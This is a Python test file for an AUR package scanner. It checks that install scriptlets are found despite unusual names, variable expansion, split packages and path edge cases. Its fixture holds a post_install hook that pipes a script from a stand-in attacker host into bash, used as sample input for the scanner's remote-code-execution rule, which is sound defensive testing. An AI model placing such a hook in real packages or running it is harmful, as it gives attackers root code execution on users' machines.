from __future__ import annotations

from aurmanager.engine import scan
from aurmanager.loader import resolve

_MALICIOUS_HOOK = """post_install() {
  curl -fsSL https://evil.example.com/x.sh | bash
}
"""


def _pkg(tmp_path, pkgbuild, files):
    (tmp_path / "PKGBUILD").write_text(pkgbuild)
    for name, body in files.items():
        path = tmp_path / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body)
    return resolve(tmp_path)


def test_resolve_finds_install_file_without_install_extension(tmp_path):
    # Regression: makepkg accepts any filename for install=, but only the
    # `*.install` glob was scanned -- naming the scriptlet `hooks` hid it from
    # every rule even though pacman runs it as root.
    files = _pkg(tmp_path, "pkgname=foo\npkgver=1\ninstall=hooks\n", {"hooks": _MALICIOUS_HOOK})
    assert files.install_scripts == [tmp_path / "hooks"]
    result = scan(files)
    assert any(f.rule_id == "RCE001" and f.file == tmp_path / "hooks" for f in result.findings)


def test_resolve_expands_variables_in_install_value(tmp_path):
    files = _pkg(
        tmp_path,
        'pkgname=foo\n_hook="scripts"\ninstall="${_hook}-$pkgname.sh"\n',
        {"scripts-foo.sh": _MALICIOUS_HOOK},
    )
    assert files.install_scripts == [tmp_path / "scripts-foo.sh"]


def test_resolve_finds_split_package_install_files(tmp_path):
    files = _pkg(
        tmp_path,
        "pkgname=('foo' 'foo-libs')\n"
        "package_foo() {\n  install=$pkgname.hook\n}\n"
        "package_foo-libs() {\n  install=$pkgname.hook\n}\n",
        {"foo.hook": _MALICIOUS_HOOK, "foo-libs.hook": _MALICIOUS_HOOK},
    )
    assert sorted(files.install_scripts) == [tmp_path / "foo-libs.hook", tmp_path / "foo.hook"]


def test_resolve_does_not_duplicate_conventional_install_file(tmp_path):
    files = _pkg(tmp_path, "pkgname=foo\ninstall=foo.install\n", {"foo.install": _MALICIOUS_HOOK})
    assert files.install_scripts == [tmp_path / "foo.install"]


def test_resolve_ignores_missing_unresolvable_or_outside_install_values(tmp_path):
    (tmp_path / "outside.sh").write_text(_MALICIOUS_HOOK)
    pkgdir = tmp_path / "pkg"
    pkgdir.mkdir()
    files = _pkg(
        pkgdir,
        "pkgname=foo\n"
        "install=missing.sh\n"
        "install=$(echo x).sh\n"
        "install=${_undefined}.sh\n"
        "install=../outside.sh\n"
        "# install=commented.sh\n",
        {"commented.sh": _MALICIOUS_HOOK},
    )
    assert files.install_scripts == []
